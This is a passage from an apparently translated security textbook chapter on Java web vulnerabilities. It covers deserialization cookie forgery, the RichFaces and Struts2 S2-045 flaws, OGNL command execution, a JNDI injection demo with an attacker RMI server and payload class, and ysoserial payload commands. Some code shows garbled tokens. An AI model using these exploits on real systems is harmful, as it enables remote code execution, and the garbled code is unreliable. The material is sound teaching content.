对`ObjectInputStream`对象调用`readObject`函数是 Java 反序列化过程的入口点，但需要考虑序列化数据的来源是否用户可控。这些数据可能来自 Web 应用的 Cookie、GET 参数、POST 参数、流数据、HTTP 头或数据库。

###### 数据特征

序列化数据的头部始终相同，但字节流在传输过程中可能经过编码。可以尝试对编码数据进行解码并检查数据前缀。正常序列化数据的字节流前缀为`ac ed 00 05`，经过 base64 算法编码后会变为`rO0AB`。

###### 漏洞利用

利用 JDK 内置`Serializable`接口编码的反序列化漏洞主要有两种不同方式。

第一种是在生成完整对象之前进行利用，即在 JDK 反序列化恶意序列化数据的过程中实现攻击效果。这种利用方式主要基于对 Java 开发的深入理解，通过频繁调用函数来寻找漏洞触发点。例如，`commons-collections` 3.1 反序列化漏洞中的经典 RCE gadget 就是以`readObject`函数为入口点，直接在依赖包中运行任意命令的利用方式。

第二种是在生成完整对象之后进行利用。例如，如果身份令牌被反序列化，那么在对象反序列化完成后，业务代码中会使用该函数或属性值。

已有许多文章介绍了第一种利用方式，因此此处不再赘述。由于篇幅限制，本文仅针对第二种利用方式给出一个示例和一个实际案例。

###### 可序列化漏洞利用形式示例

以下通过案例分析帮助熟悉反序列化漏洞的利用形式。

###### (1) 用于身份验证的 ClientInfo 类。

```java
public class ClientInfo implements Serializable {
    private static final long serialVersionUID = 1L;
    private String name;
    private String group;
    private String id;

    public ClientInfo(String name, String group, String id) {
        this.name = name;
        this.group = group;
        this.id = id;
    }

    public String getName() {
        return name;
    }

    public String getGroup() {
        return group;
    }

    public String getId(){
        return id;
    }
}
```

###### (2) ClientInfoFilter 类是一个拦截器，用于解析和转换客户端传输的 Cookie。



其中`doFilter()`函数如下所示。

```java
public void doFilter(ServletRequest request, ServletResponse response, FilterChain chain) throws IOException, ServletException {
    Cookie[] cookies = ((HttpServletRequest) request).getCookies();
    boolean exist = false;
    Cookie cookie = null;
    if (cookies != null) {
        for (Cookie c : cookies) {
            if (c.getName().equals("cinfo")) {
                exist = true;
                cookie = c;
                break;
            }
        }
    }
    if (exist) {
        String b64 = cookie.getValue();
        Base64.Decoder decoder = Base64.getDecoder();
        byte[] bytes = decoder.decode(b64);
        ClientInfo cinfo = null;
        if (b64.equals("") || bytes == null) {
            cinfo = new ClientInfo("Anonymous", "normal", ((HttpServletRequest) request).getRequestedSessionId());
            Base64.Encoder encoder = Base64.getEncoder();
            try {
                bytes = Tools.create(cinfo);
            } catch (Exception e) {
                e.printStackTrace();
            }
            cookie.setValue(encoder.encodeToString(bytes));
        } else {
            try {
                cinfo = (ClientInfo) Tools.parse(bytes);
            } catch (Exception e) {
                e.printStackTrace();
            }
        }
        ((HttpServletRequest) request).getSession().setAttribute("cinfo", cinfo);
    } else {
        Base64.Encoder encoder = Base64.getEncoder();
        try {
            ClientInfo cinfo = new ClientInfo("Anonymous", "normal", ((HttpServletRequest) request).getRequestedSessionId());
            byte[] bytes = Tools.create(cinfo);
            cookie = new Cookie("cinfo", encoder.encodeToString(bytes));
            cookie.setMaxAge(60 * 60 * 24);
            ((HttpServletResponse) response).addCookie(cookie);
            ((HttpServletRequest) request).getSession().setAttribute("cinfo", cinfo);
        } catch (Exception e) {
            e.printStackTrace();
        }
    }
    chain.doFilter(request, response);
}
```

上述代码的大致意思是轮询 cookie，找出哪个 cookie 的键值为`cinfo`，否则就初始化`ClientInfo("Anonymous", "normal", ((HttpServletRequest) request).getRequestedSessionId());`。返回一个名为`cinfo`的 cookie（经过编码），否则通过解码操作恢复`ClientInfo`对象。

###### 1. (3)

用于序列化和反序列化的`Tools`对象。

```java
public class Tools {
    static public Object parse(byte[] bytes) throws Exception {
        ObjectInputStream ois = new ObjectInputStream(new ByteArrayInputStream(bytes));
        return ois.readObject();
    }

    static public byte[] create(Object obj) throws Exception {
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        ObjectOutputStream outputStream = new ObjectOutputStream(bos);
        outputStream.writeObject(obj);
        return bos.toByteArray();
    }
}
```

现在存在一个上传点，但用户身份是通过以下代码与`ClientInfo`进行校验的。

```java
@RequestMapping("/uploadpic.form")
public String upload(MultipartFile file, HttpServletRequest request, HttpServletResponse response) throws Exception {
    ClientInfo cinfo = (ClientInfo) request.getSession().getAttribute("cinfo");
    if (!cinfo.getGroup().equals("webmanager"))
        return "notaccess";
    if (file == null)
        return "uploadpic";
    // 原始文件名
    String originalFilename = ((DiskFileItem) ((CommonsMultipartFile) file).getFileItem()).getName();
    String realPath = request.getSession().getServletContext().getRealPath("/Web-INF/resource/");
    String path = realPath + originalFilename;
    file.transferTo(new File(path));
    request.getSession().setAttribute("newpicfile", path);
    return "uploadpic";
}
```

如果用户具有`webmanager`权限，他/她将能够执行文件上传操作，因此我们需要构造`ClientInfo`属性。

伪造`ClientInfo`的过程很简单：创建一个新项目，将`Tools`和`ClientInfo`的代码复制到`Tools.java`和`ClientInfo.java`文件中，然后编写并运行`Main.java`主函数，以获取具有`webmanager`权限的 cookie。

```java
System.out.println("webmanager: " + encoder.encodeToString(Tools.create(new ClientInfo("test", "webmanager", "1"))));
```

最后，使用伪造的 cookie 浏览`Upload.form`页面，上传文件以获取服务器权限。我们可以从这个反序列化漏洞的示例中学习其利用方式和过程。但对于实际操作，你需要构建自己的、与程序结构兼容的`EXP`。受反序列化漏洞影响的第三方库是相同的，唯一的区别在于触发漏洞的过程。

###### 2. 可序列化漏洞利用形式示例：CVE-2018-14667

该漏洞编号授予 RichFaces 框架。JBOSS RichFaces 和 Apache myfaces 是两个知名的 JSF 实现项目。该漏洞是由于接受来自客户端的不可信序列化数据并对其进行反序列化造成的，尽管在恶意数据中应用了基于白名单的过滤器，但由于设计缺陷，最终被绕过并导致远程代码执行（RCE）。

一些安全研究人员对其历史漏洞进行了分析，并得出结论：随着白名单的加入，无法通过第一种利用形式构建利用链，因此他们认为不再存在利用链，但在 2018 年又出现了一个带白名单的利用链。

RichFaces 3.4 中反序列化类的白名单如图 10.49 所示，已知依赖包中的 Gadget 都不起作用，反序列化的类必须是图中类的类或其子类。注意，`javax.el.Expression`类是 EL 表达式的主要接口之一，EL 表达式可以执行任意代码。现在的思路是，如果反序列化的类是`Expression`的子类，并且在后续的程序执行流程中调用了该表达式，就可以触发 RCE 漏洞。此 CVE 使用了`Expression`的一个子类，并找到了函数调用`MethodExpression#invoke`和`ValueExpression#getValue`来绕过白名单限制并导致 RCE。

![images/506531_1_En_10_Chapter/506531_1_En_10_Fig49_HTML.png](img/506531_1_En_10_Fig49_HTML.png)

图 10.49 RichFaces 3.4 中反序列化类的白名单

反序列化数据在`org.ajax4jsf.resource.LookAheadObjectInputStream#resolveClass`中进行检查，代码如下。

```java
/**
 * Only deserialize primitive or whitelisted classes
 */
@Override
protected Class<?> resolveClass(ObjectStreamClass desc) throws IOException, ClassNotFoundException {
    Class<?> primitiveType = PRIMITIVE_TYPES.get(desc.getName());
    if (primitiveType != null) {
        return primitiveType;
    }
    if (!isClassValid(desc.getName())) {
        throw new InvalidClassException("Unauthorized deserialization attempt", desc.getName());
    }
    return super.resolveClass(desc);
}
```

上述代码首先调用`desc.getName`获取要反序列化的类的名称，然后使用`isClassValid`函数进行白名单检查，代码如下。

```java
boolean isClassValid(String requestedClassName) {
    if (whitelistClassNameCache.containsKey(requestedClassName)) {
        return true;
    }
    try {
        Class<?> requestedClass = Class.forName(requestedClassName);
        for (Class baseClass : whitelistBaseClasses) {
            if (baseClass.isAssignableFrom(requestedClass)) {
                whitelistClassNameCache.put(requestedClassName, Boolean.TRUE);
                return true;
            }
        }
    } catch (ClassNotFoundException e) {
        return false;
    }
    return false;
}
```

`whitelistClassNameCache`包含一些基类，如`String`、`Boolean`、`Byte`等。如果一个类不是基类之一，并且也不是白名单中的类或其子类，则函数返回`false`，并抛出异常以停止反序列化。



CVE-2018-14667 漏洞最终在`org.ajax4jsf.resource.UserResource`中发现了对`javax.el.Expression`子类的函数调用，分别定义在`UserResource#send`和`UserResource#getLastModified`中。

```java
public void send(ResourceContext context) throws IOException {
    UriData data = (UriData) restoreData(context);
    FacesContext facesContext = FacesContext.getCurrentInstance();
    if (null != data && null != facesContext) {
        // Send headers
        ELContext elContext = facesContext.getELContext();
        // Send content
        OutputStream out = context.getOutputStream();
        MethodExpression send = (MethodExpression) UIComponentBase.restoreAttachedState(facesContext, data.createContent);
        send.invoke(elContext, new Object[]{out, data.value});
        try {
            // https://jira.jboss.org/jira/browse/RF-8064
            out.flush();
            out.close();
        } catch (IOException e) {
            // Ignore it, stream would be already closed by user bean.
        }
    }
}
```

由于上述代码调用了`MethodExpression#invoke`，其中`data`是用户可控的反序列化结果，并且代表了在调用`invoke`函数时传入的 EL 表达式语句，因此触发了 RCE 漏洞。

```java
@Override
public Date getLastModified(ResourceContext resourceContext) {
    UriData data = (UriData) restoreData(sourceContext);
    FacesContext facesContext = FacesContext.getCurrentInstance();
    if (null != data && null != facesContext) {
        ELContext elContext = facesContext.getELContext();
        // Send headers
        if (data.modified != null) {
            ValueExpression binding = (ValueExpression) UIComponentBase.restoreAttachedState(facesContext, data.modified);
            Date modified = (Date) binding.getValue(elContext);
            if (null != modified) {
                return modified;
            }
        }
    }
    return super.getLastModified(resourceContext);
}
```

上述代码调用了`ValueExpression#getValue`，这同样会触发 EL 表达式的执行。

更详细的分析和 EXP 脚本可以在`https://xz.aliyun.com/t/3264`找到，供有兴趣者参考。EL 将在后文进行详细描述和分析。

### 10.2.7 表达式注入

#### 10.2.7.1 表达式注入概述

对于 Java Web，有两种常见的漏洞类型可以导致命令执行：反序列化和表达式语言注入，它们本质上都是远程命令执行或远程代码执行漏洞。然而，这些 RCE 漏洞都有一个共同特点——它们是过滤不严或滥用功能的结果，允许攻击者构造相应的表达式来触发命令或代码执行漏洞。这些漏洞中最著名的是 Struts2 中的 OGNL 漏洞。

表达式注入漏洞是由于应用程序对外部输入的过滤不佳或使用不当造成的，这使得攻击者能够控制 EL（表达式语言）解释器使用的参数，最终导致表达式注入。

EL 的功能是允许开发者在上下文中获取对象并调用 Java 方法，因此如果存在表达式注入漏洞，攻击者可以利用表达式语言本身的特性来执行任意代码，从而导致命令执行。在 Java Web 框架的情况下，框架通常为每个框架使用一种表达式，这意味着框架中的一个表达式注入漏洞将“杀死”所有基于该框架的 Web 应用程序。这就是为什么 Struts2 每次发现 OGNL RCE 漏洞时都成为“血腥地狱”的原因。

除了“绑定”到框架的表达式（例如 Struts2 与 OGNL）之外，还有许多其他表达式注入的情况，例如 Groovy 代码注入、SSTI（服务器端模板注入）等，这些漏洞都是由于攻击者能够控制进入表达式解析器的数据造成的。

#### 10.2.7.2 表达式注入漏洞特征

Java 中有多种表达式语言，在各自的领域执行不同的功能，这里介绍两种与流行的 Java Web 框架密切相关的表达式语言。同时，这两种表达式语言在发生表达式注入时造成的危害最大。

Struts2-OGNL：“漏洞之王”，由于 Struts2 的恐怖覆盖率，每次出现新的表达式注入漏洞都会产生巨大影响。它也是攻击者和防御者理解最透彻的表达式语言。

Spring-SPEL：SPEL，即 Spring EL，是 Spring 框架专有的 EL 表达式。与其他表达式语言相比，其使用范围相对较窄，但考虑到 Spring 框架的广泛使用，它仍然值得研究。

在 OGNL 和 SPEL 中，触发漏洞的关键在于表达式的解析部分。

例如，以下是使用 OGNL 代码执行系统命令的示例。

```java
import ognl.Ognl;
import ognl.OgnlContext;
import ognl.OgnlException;

public class Test {
    public static void main(String[] args) throws OgnlException {
        OgnlContext context = new OgnlContext();
        // @[class full name (including package path) @[method|value name]]
        // Execute command
        Object obj = Ognl.getValue("@java.lang.Runtime@getRuntime().exec('open /Applications/Calculator.app')", context);
        System.out.println(obj);
    }
}
```

运行示例代码将启动计算器应用程序（由于我们使用的是 MacOS，系统命令的执行方式与 Windows 不同）。表达式解析的三个要素是：表达式、上下文（上面示例中的`context`）和`getValue()`以开始执行。这些也是表达式注入漏洞必不可少的三个主要因素。可控的表达式、绕过上下文中过滤机制的方法以及执行表达式本身的语句，这三者串联起来就构成了一个表达式注入 Gadget。

#### 10.2.7.3 表达式结构概述

“理解如何以及为什么”是专注于信息安全领域的人非常重要的素质。以下以 OGNL 为例，简要解释表达式解析结构的组成，这对于理解表达式注入漏洞非常有帮助。

1.  root 和 context

OGNL 中最重要的两个部分是 root 对象和 context。

*   root：可以认为 root 是一个 Java 对象。表达式指定的所有操作都是对 root 对象执行的。

*   context：对象运行的上下文。context 是一个 MAP 结构，使用键值对来描述对象的属性和值。

处理 OGNL 的顶层对象是一个 Map 对象，通常称为上下文映射或上下文，它包含 root 对象。root 对象的属性可以直接在表达式中引用，如果需要引用另一个对象，则需要使用“#”标签。

Struts2 将 OGNL 上下文转换为`ActionContext`，并将 root 和其他对象（包括应用程序、会话、请求上下文）转换为`ValueStack`。参见图 10.50。

![Fig. 10.50](img/506531_1_En_10_Fig50_HTML.png)

图 10.50

引自 Apache OGNL 官方文档

2.  ActionContext

`ActionContext`是 action 的上下文，本质上是一个 Map 对象，可以看作是属于 action 的小型数据库，其中存储了 action（线程）整个生命周期中使用的数据。`ActionContext`在 ognl 中充当 context，参见图 10.51。

![Fig. 10.51](img/506531_1_En_10_Fig51_HTML.png)

图 10.51

`ActionContext`在 ognl 中充当 context

`ActionContext`中的三个常见作用域是`request`、`session`和`application`。

*   `attr`作用域包含上述三个作用域的所有属性，如果存在重复，则使用`request`字段中的属性。




*   `parameters` 作用域保存了通过 HTTP 表单提交的参数。

*   `VALUE_STACK` 通常被称为 `ValueStack`，其值可以通过 `ActionContext` 访问。

1.  3.

    值栈

值栈本身是一个 `ArrayList`，它充当 OGNL 的根，参见图 10.52。![](img/506531_1_En_10_Fig52_HTML.png)

图 10.52

值栈本身是一个 `ArrayList`，它充当 OGNL 的根

这个根在源代码中被称为 `CompoundRoot`，它也是一个栈。对值栈的每一次操作，无论是弹出还是压入，实际上都是对 `CompoundRoot` 的相应操作。当访问一个 action 时，该 action 会被添加到栈顶，而提交的表单参数则通过从值栈顶部到底部查找相应的属性来赋值。这里的上下文指的是 `ActionContext`，它使得在值栈中更容易找到 action 的属性。

1.  4.

    `ActionContext` 与值栈的关系。

事实上，`ActionContext` 和值栈是一种“相互包含”的关系，确切地说，值栈是 `ActionContext` 的一部分，而 `ActionContext` 描述的不仅仅是 OGNL 上下文的替代品，毕竟它更多是为了给 action 构建一个独立的运行环境（一个新的线程），这样 `ActionContext` 中的属性就可以通过值栈访问，反之亦然。实际上，可以用一个非标准的表达式来描述这种关系：值栈可以被视为 `ActionContext` 的索引，既可以通过索引直接在表中查找数据，也可以通过索引找到表中所有数据，就像一本书和目录之间的关系。

1.  5.

    总结

理解了表达式结构之后，让我们回顾一下表达式注入漏洞。你会发现，表达式注入漏洞的关键在于使用表达式来操作上下文的内容。我们需要特别注意 `ActionContext` 和值栈之间的关系，因为表达式可以操作线程的上下文，这可能导致严重的远程代码执行（RCE）。

#### 10.2.7.4 S2-045 总结分析

S2-045 是一个非常经典的表达式注入漏洞。我们将通过这个漏洞向你展示一个完整的表达式注入过程。整体的触发流程如下。

```
MultiPartRequestWrapper$MultiPartRequestWrapper:86 # 处理请求
JakartaMultiPartRequest$parse:67 # 处理上传请求并捕获上传异常
JakartaMultiPartRequest$processUpload:91 # 请求解析
JakartaMultiPartRequest$parseRequest:147 # 创建请求消息解析器以解析上传请求
JakartaMultiPartRequest$createRequestContext # 初始化消息解析器
FileUploadBase$parseRequest:334 # 处理符合 multipart/form-data 的流数据。
FileUploadBase$FileItemIteratorImpl:945 # 抛出 ContentType 错误异常
##### 将 ContentType 添加到错误消息中。
JakartaMultiPartRequest$parse:68 # 处理文件上传异常
AbstractMultiPartRequest$buildErrorMessage:102 # 构建错误消息
LocalizedMessage$LocalizedMessage:35 # 构造函数赋值
FileUploadInterceptor$intercept:264 # 进入文件上传流程，并处理文件上传错误消息。
LocalizedTextUtil$findText:391 # 查找本地化的文本消息
LocalizedTextUtil$findText:573 # 获取默认消息
##### 以下是 ognl 表达式的提取和执行。
LocalizedTextUtil$getDefaultMessage:729
TextParseUtil$translateVariables:44
TextParseUtil$translateVariables:122
TextParseUtil$translateVariables:166
TextParser$evaluate:11
OgnlTextParser$evaluate:10
```

1.  1.

    触发点分析

S2-045 漏洞在于，当 Struts2 处理 `Content-Type` 时，如果获取到一个意外的值，就会引发异常。在处理这个异常的过程中，可能会触发一个远程代码执行（RCE）漏洞。

漏洞描述告诉我们，当 Struts2 使用 Jakarta Multipart 解析器处理文件上传时，可能导致 RCE。而 Jakarta Multipart 解析器是 Struts2 的默认组件之一，位于 `org.apache.struts2.dispatcher.multipart.JakartaMultiPartRequest`。

追溯到调用验证函数的语句，它位于 Struts2 的 `FileUploadInterceptor` 中，其功能是处理文件上传。

```java
MultiPartRequestWrapper multiWrapper = (MultiPartRequestWrapper) request;
if (multiWrapper.hasErrors()) {
    for (LocalizedMessage error : multiWrapper.getErrors()) {
        if (validation ! = null) {
            validation.addActionError(LocalizedTextUtil.findText(error.getClazz()), \\ DID.error.getTextKey(), ActionContext.getContext().getLocale(), \\ DIDN'T.error.getDefaultMessage(), error.getArgs()));
        }
    }
}
```

接下来是 `LocalizedTextUtil.findText`。

```java
public static String findText(Class aClass, String aTextName, Locale locale,
    String defaultMessage, Object[] args) {
    ValueStack valueStack = ActionContext.getContext().getValueStack();
    return findText(aClass, aTextName, locale, defaultMessage, args, valueStack);
}
```

根据第 10.2.7.4 节，这里将值栈作为参数传递给 `findText( )` 方法。这个方法的代码很长，所以我们只展示关键部分。

```java
GetDefaultMessageReturnArg result;
if (indexedTextName == null) {
    result = getDefaultMessage(aTextName, locale, valueStack, args, defaultMessage);
} else {
    result = getDefaultMessage(aTextName, locale, valueStack, args, null);
    if (result ! = null && result.message ! = null) {
        return result.message;
    }
    result = getDefaultMessage(indexedTextName, locale, valueStack, args, defaultMessage);
}
```

这里调用了 `getDefaultMessage( )` 方法。在该方法内部，你可以找到一个名为 `buildMessageFormat( )` 的方法来格式化消息。而消息是由 `TextParseUtil.translateVariable` 生成的。

```java
if (message ! = null) {
    MessageFormat mf = buildMessageFormat(TextParseUtil.translateVariables(message, \\\)).valueStack), locale);
    String msg = formatWithNullDetection(mf, args);
    result = new GetDefaultMessageReturnArg(msg, found);
}
```

追溯到 `TextParseUtil.translateVariables` 的实现，你会发现它将消息视为一个表达式，并对其进行解析和执行。

```java
public static String translateVariables(String expression, ValueStack stack) {
    return translateVariables(new char[]{'$', '%'}, expression, stack, String.class, null).toString();
}

public static Object translateVariables(char[] openChars, String expression,
    final ValueStack stack, final Class asType, final ParsedValueEvaluator evaluator,
    int maxLoopCount) {
    ParsedValueEvaluator ognlEval = new ParsedValueEvaluator() {
        public Object evaluate(String parsedValue) {
            Object o = stack.findValue(parsedValue, asType);
            if (evaluator ! = null && o ! = null) {
                o = evaluator.evaluate(o.toString()));
            }
            return o;
        }
    };
    TextParser parser = ((Container)stack.getContext().get(ActionContext.CONTAINER)). \\getInstance(TextParser.class);
    return parser.evaluate(openChars, expression, ognlEval, maxLoopCount);
}
```

向上追溯，原来消息是由 `defaultMessage` 生成的，所以这个表达式与 `defaultMessage` 相关。

1.  2.

    可控点分析

基于触发点分析，如果你能控制 `defaultMessage`，你就可以自定义表达式来触发远程代码执行（RCE）漏洞。参见以下代码。

```java
if (multiWrapper.hasErrors()) {
    for (LocalizedMessage error : multiWrapper.getErrors()) {
        if (validation ! = null) {
            validation.addActionError(LocalizedTextUtil.findText(error.getClazz()), \\ DID.error.getTextKey(), ActionContext.getContext().getLocale(), \\ DIDN'T.error.getDefaultMessage(), error.getArgs()));
        }
    }
}
```

我们知道 `defaultMessage` 是由 `error.getTextKey()` 生成的，所以它与引发的异常有关。




继续向上追溯，我们发现该消息与 Struts2 处理文件上传请求的逻辑有关。

Struts2 默认用于处理文件上传请求的组件是`org.apache.struts2.dispatcher.multipart.JakartaMultiPartRequest`，其异常处理器定义如下。

```java
try {
    setLocale(request);
    processUpload(request, saveDir);
} catch (FileUploadException e) {
    LOG.warn("Request exceeded size limit!", e);
    LocalizedMessage errorMessage;
    if(e instanceof FileUploadBase.SizeLimitExceededException) {
        FileUploadBase.SizeLimitExceededException ex = (FileUploadBase.SizeLimitExceededException) e;
        errorMessage = buildErrorMessage(e, new Object[]{ex.getPermittedSize(), ex.getActualSize()});
    }
}
```

可以看到，错误消息是由`buildErrorMessage`生成的。其实现如下。

```java
protected LocalizedMessage buildErrorMessage(Throwable e, Object[] args) {
    String errorKey = "struts.messages.upload.error." + e.getClass().getSimpleName();
    LOG.debug("Preparing error message for key: [{}]", errorKey);
    return new LocalizedMessage(this.getClass(), errorKey, e.getMessage(), args);
}
```

通过调用`e.getMessage()`来获取异常中包含的消息。然后该消息被赋值给`LocalizedMessage`的`defaultMessage`。这个`defaultMessage`就是后来触发漏洞的消息，也就是说，表达式是通过`e.getMessage()`传递到解析引擎中的，因此你只需要查明异常类中的消息是否可控。

当追溯到`processUpload`方法时，可以看到以下代码。

```java
public FileItemIterator getItemIterator(RequestContext ctx) throws FileUploadException, IOException {
    try {
        return new FileItemIteratorImpl(ctx);
    } catch (FileUploadIOException e) { // unwrap encapsulated SizeException
        throw (FileUploadException) e.getCause();
    }
}
```

最后是`FileItemIteratorImpl`文件。

```java
String contentType = ctx.getContentType();
if ((null == contentType) || (!contentType.toLowerCase(Locale.ENGLISH).startsWith(MULTIPART))) {
    throw new InvalidContentTypeException(format("the request doesn't contain a %s or %s stream, content type header is %s",
        MULTIPART_FORM_DATA, MULTIPART_MIXED, contentType));
}
```

从上述代码可以看出，如果`contentType`为空或不以`multipart`开头，就会抛出错误，并且`contentType`会被添加到错误消息中，而这正是我们可以控制的地方。如果构造一个`contentType`为 OGNL 表达式的请求，就可能导致 OGNL 表达式注入。

#### 10.2.7.5 表达式注入总结

分析或挖掘表达式注入时，三个最重要的特征是：表达式可控、绕过上下文中的过滤机制、以及找到表达式执行的点。它们在一个完整的利用链中相互关联。

### 10.2.8 Java Web 漏洞利用

Java Web 的利用方法与其他常见的利用方法不同。常见的利用方法包括：通过 HTTP 请求触发漏洞（包括表达式注入）、远程类加载利用（常见的利用方法是 JNDI）。本节将以 2019 年 4 月暴露的 Weblogic `wls9-async`组件 RCE（CVE-2019-2725）为例进行说明。

#### 10.2.8.1 JNDI 注入

1.  JNDI 注入概述

JNDI（Java 命名和目录接口）是 Sun Microsystems 提供的一种标准 Java 基础接口。客户端使用此接口通过名称搜索和发现数据或对象，因此它也是一种键值模型。

命名服务和目录服务是 JNDI 的关键。

命名服务是将名称绑定到值的实体，它本身提供了一个名为`lookup`的工具，用于根据名称查找对象。

目录服务是一种特殊的命名服务，可以存储或用于查询“目录对象”。目录对象可以与对象属性相关联，因此目录服务提供了扩展操作对象属性的能力。

要在命名服务和目录服务中存储 Java 对象，我们可以使用字节码的序列化字符串来表示该对象。并非所有对象都可以绑定到字节码，因为序列化的字节码可能太大或太长。JNDI 命名引用可以指定一个远程对象工厂来创建 Java 对象，这解决了字节码过长无法绑定的问题。

JNDI 引用中有两个重要参数。

*   引用地址：远程引用地址，例如`rmi://server/ref`。
*   远程工厂：用于初始化对象的远程工厂类，包括工厂类的名称和代码库（工厂类文件的路径）。

引用对象可以使用特定的工厂创建 Java 对象。用户可以指定远程对象工厂地址，如果远程对象地址可由用户控制，则可能产生安全问题，参见图 10.53。

![图 10.53 来自 BlackHat 的 PPT (2016)](img/506531_1_En_10_Fig53_HTML.png)

首先，攻击者将有效载荷绑定到攻击者控制的目录服务器（RMI 服务器）。然后，攻击者将其控制的目录服务器地址传递到漏洞服务器的 JNDI `lookup()`方法中。漏洞服务器执行`lookup()`方法，连接到攻击者控制的目录服务器（RMI 服务器），并返回攻击者绑定的有效载荷。

JNDI 注入的关键在于动态协议切换。`lookup()`方法允许在给定绝对路径作为参数的情况下使用任何协议和提供程序。因此，当`lookup()`中的参数可控时，就可能导致 JNDI 注入，前提是上下文对象需要是`InitialContext`或其子类（`InitialDirContext`、`InitialLdapContext`）初始化的对象。

因此，JNDI 注入需要两个主要条件。

*   上下文对象由`InitialContext`或其子类初始化。其`lookup()`方法允许动态协议切换。
*   `lookup()`参数可控。

2.  JNDI 实践

以下展示了一个我实现的 JNDI 演示，以加深对 JNDI 的理解。

(1) 建立一个易受攻击的服务

基于攻击所需的要求，有两个关键点：建立一个上下文，并且`lookup()`方法中的地址可控。例如：

```java
import javax.naming;
import javax.initial.InitialContext;

public class VulnerableServer {
    public static void main(String[] args) throws Exception {
        String uri = "rmi://127.0.0.1:2000/Exploit";
        Context ctx = new InitialContext();
        ctx.lookup(uri);
    }
}
```

出于测试目的，你可以手动更改要查找的 URI 地址。

(2) 建立攻击者控制的目录服务

攻击者可以控制的目录服务需要将其自身有效载荷的地址绑定到目录服务，同时确保目录服务可以访问有效载荷的地址。

```java
import com.sun.jndi.rmi.registry.ReferenceWrapper;
import javax.nursing.Reference;
import java.rmi.registry.LocateRegistry;
import java.rmi.registry.Registry;

public class AttackServer {
    public static void main(String[] args) throws Exception {
        Registry registry = LocateRegistry.createRegistry(2000);
        Reference reference = new Reference("Exploit", "Exploit", "http://127.0.0.1:9999/");
        ReferenceWrapper referenceWrapper = new ReferenceWrapper(reference);
        registry.bind("Exploit", referenceWrapper);
    }
}
```

这将有效载荷放在攻击者服务器的 9999 端口上，同时目录服务监听 2000 端口，并将有效载荷绑定到`Exploit`类（位于目录服务上）。

(3) 演示效果



首先，你需要准备载荷。

```java
public class Exploit {
    public Exploit() {
        try {
            String cmd = "open /Applications/Calculator.app";
            final Process process = Runtime.getRuntime().exec(cmd);
            printMessage(process.getInputStream());
            printMessage(process.getErrorStream());
            int value = process.waitFor();
            System.out.println(value);
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    public static void printMessage(final InputStream input) {
        new Thread(new Runnable() {
            @Override
            public void run() {
                Reader reader = new InputStreamReader(input);
                BufferedReader bf = new BufferedReader(reader);
                String line = null;
                try {
                    while ((line = bf.readLine()) != null) {
                        System.out.println(line);
                    }
                } catch (IOException e) {
                    e.printStackTrace();
                }
            }
        }).start();
    }
}
```

将载荷部署到攻击者自己的服务器上，并确保其可访问，这里使用 `php -S` 命令启动 HTTP 服务，参见图 10.54。连接到攻击者控制下的目录服务和易受攻击的服务将执行载荷，并执行攻击者设置的载荷，在本例中是启动计算器，参见图 10.55。

![](img/506531_1_En_10_Fig54_HTML.png)

图 10.54

启动 HTTP 服务

![](img/506531_1_En_10_Fig55_HTML.png)

图 10.55

启动计算器

##### 1. (5) 真实环境中的演示

在真实场景中，许多漏洞是通过 JDNI 方式被利用的，以下是一个如何在实践中应用此方法的示例，以 2019 年发布的 Weblogic RCE（`CVE-2019-2725`）为例。如果你对该漏洞感兴趣，我们建议你扫描下方二维码阅读这篇文章。

![](img/506531_1_En_10_Figa_HTML.png)

除了使用反序列化利用链外，该漏洞还可以使用 `CVE-2018-3191` 漏洞的利用链来传递目录服务地址，这可能导致 JDNI 注入并执行任意命令。

设置好攻击者的目录服务器（与上述演示相同）后，打开目录服务器监听端口，参见图 10.56。

![](img/506531_1_En_10_Fig56_HTML.png)

图 10.56

测试代码

使用 EXP 通过以下命令生成序列化数据。

```
java -jar weblogic-spring-jndi-10.3.6.0.jar rmi://127.0.0.1:2000/Exploit > poc2
```

将序列化数据转换为漏洞所需的 `ByteArray`（此处选择 `UnitOfWorkChangeSet`）。发送带有生成载荷的请求，将触发 JDNI 注入，并弹出计算器，参见图 10.57。

##### 2. (6) 攻击限制

Oracle 自 `jdk8u121` 起设置了 `com.sun.jndi.rmi.object.trustURLCodebase=false`，以限制 RMI 利用从远程位置加载类 `com.sun.jndi.rmi.registry.RegistryContext#decodeObject`。

![](img/506531_1_En_10_Fig57_HTML.png)

图 10.57

结果

Oracle 自 `jdk8u191` 起设置了 `com.sun.jndi.ldap.object.trustURLCodebase=false`，以限制使用 LDAP 从远程位置加载类。

对于 `jdk8u191` 之后的版本，JDNI 注入非常难以利用。但仍然存在有限制的方法可以绕过它。当应用程序在 Tomcat 8 上启动时，可以通过 `javax.el` 包绕过。然而，Tomcat 7 默认没有 `javax.el` 包。由于篇幅限制，我不会在此详细说明，但有关更详细的信息，你可以参考以下文档。

*   https://www.veracode.com/blog/research/exploiting-jndi-injections-java

#### 10.2.8.2 反序列化利用工具 ysoserial/marshalsec

`ysoserial`/`marshalsec` 都是反序列化 Gadget 集合。当发现反序列化漏洞时，需要向反序列化函数调用传递一串序列化数据，使其完成反序列化并执行我们期望的操作（通常是远程命令执行）。既然你已经找到了一个可控的反序列化点，你仍然需要一个可以执行命令的载荷。是时候使用 `ysoserial` 和 `marshalsec` 来生成载荷了（详情请参见 Github）。

为了快速构建漏洞环境，你可以从 Github 下载代码并按如下方式部署到 Tomcat。

```
git clone https://github.com/apache/shiro.git
git checkout shiro-root-1.2.4
/shiro/samples/web
```

接下来，要让 shiro 运行起来，你需要修改 `pom.xml` 文件，添加以下代码。

```xml
<dependency>
    <groupId>javax.servlet</groupId>
    <artifactId>jstl</artifactId>
    <!-- here you need to set jstl to 1.2 -->
    <version>1.2</version>
    <scope>runtime</scope>
</dependency>
```

然后使用 `MVN` 将项目编译为 WAR 包，将 `target` 目录中生成的 `samples-web-1.2.4.war` 复制到 Tomcat 的 `webapps` 目录，并将 war 包重命名为 `shiro.war`。启动 Tomcat 并浏览 `http://localhost:8080/shiro`，你可以看到 shiro 演示已经启动并运行，如图 10.58 所示。

![](img/506531_1_En_10_Fig58_HTML.png)

图 10.58

shiro 演示已启动并运行

初步检测漏洞的一个好方法是使用 `ysoserial` 的 `URLDNS` Gadget 结合 `dnslog`（此处使用 `ceye`）。

首先，使用 `ysoserial` 生成 URL DNS 载荷。

```
java -jar ysoserial-master-ff59523eb6-1.jar URLDNS 'http://shiro.rrjva1.ceye.io' > poc
```

